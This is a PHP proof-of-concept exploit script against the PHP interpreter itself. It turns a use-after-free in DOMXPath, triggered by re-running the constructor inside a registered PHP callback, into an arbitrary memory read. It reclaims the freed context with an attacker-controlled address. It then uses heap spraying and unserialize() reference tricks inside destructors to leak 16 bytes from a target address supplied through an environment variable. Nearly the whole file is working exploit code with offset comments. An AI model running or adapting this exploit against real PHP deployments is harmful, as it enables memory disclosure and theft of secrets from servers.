<?php
error_reporting(0);
register_shutdown_function(function() { exit(0); });

$addr_str = getenv('READ_TARGET_ADDR');
if ($addr_str === false) exit(1);
$target = intval($addr_str, 16);
$GLOBALS['target'] = $target;

// === PART 1: XPATH UAF — reclaim freed xmlXPathContext (376 bytes) ===
// Place READ_TARGET_ADDR at access_offset=16 (nb_variables_unused field).
$doc = new DOMDocument();
$doc->loadXML('<root><a>1</a></root>');
$xpath = new DOMXPath($doc);
$xpath->registerNamespace('php', 'http://php.net/xpath');
$xpath->registerPhpFunctions();
$GLOBALS['xpath'] = $xpath;

$d2 = new DOMDocument();
$d2->loadXML('<other/>');
$GLOBALS['d2'] = $d2;

$textNode = $d2->createTextNode("X");
$GLOBALS['textNode'] = $textNode;

$addr_bytes = pack("P", $target);
$reclaim = str_repeat("\x00", 375);
for ($i = 0; $i < 8; $i++) {
    $reclaim[16 + $i] = $addr_bytes[$i];
}
$GLOBALS['reclaim'] = $reclaim;

function evil($v = null) {
    $GLOBALS['xpath']->__construct($GLOBALS['d2']);
    $GLOBALS['textNode']->data = $GLOBALS['reclaim'];
    return 'z';
}

$xpath->evaluate('php:function("evil")');

// === PART 2: READ SECRET via unserialize arData trick ===
// Spray fake non-refcounted IS_STRING with str = target - 16 into bin-320.
// str->len at target+0 = secret[0..7], str->val at target+8 = secret[8..15].

class X {
    public static int $x_count = 0;
    public static array $spray = [];
    public static bool $sprayed = false;

    public function __destruct() {
        self::$x_count++;
        if (self::$x_count > 128) return;
        @unserialize('a:1:{i:0;s:4:"AAAA";}');
        @unserialize('a:2:{i:0;O:5:"Probe":0:{};i:0;i:0;}');
    }
}

class Probe {
    public static int $p_count = 0;
    public static bool $leaked = false;

    public function __destruct() {
        self::$p_count++;
        if (self::$p_count > 55) return;
        if (self::$p_count <= 50) return;

        if (!X::$sprayed) {
            X::$sprayed = true;
            $target = $GLOBALS['target'];
            $str_ptr = $target - 16;
            $ab = pack("P", $str_ptr);

            $base = str_repeat("\x00", 295);
            for ($j = 0; $j < 8; $j++) {
                $base[40 + $j] = $ab[$j];
            }
            $base[48] = "\x06";
            $base[49] = "\x00";

            for ($i = 0; $i < 8000; $i++) {
                $s = $base;
                $s[0] = chr($i & 0xff);
                $s[1] = chr(($i >> 8) & 0xff);
                X::$spray[] = $s;
            }
        }

        if (self::$leaked) return;

        foreach ([259, 264, 269, 274, 279, 284, 289, 294] as $r) {
            $result = @unserialize("a:1:{i:0;R:$r;}");
            if (!is_array($result) || !isset($result[0])) continue;
            $val = $result[0];
            if (!is_string($val)) continue;

            $raw_len = strlen($val);
            $val_bytes = substr($val, 0, 8);
            if (strlen($val_bytes) < 8) continue;

            $len_bytes = pack("P", $raw_len);
            echo bin2hex($len_bytes . $val_bytes);
            self::$leaked = true;
            return;
        }
    }
}

$n = 128;
$payload = "a:" . ($n * 2) . ":{";
for ($i = 0; $i < $n; $i++) {
    $payload .= "i:$i;O:1:\"X\":0:{}";
    $payload .= "i:$i;i:0;";
}
$payload .= "}";

@unserialize($payload);
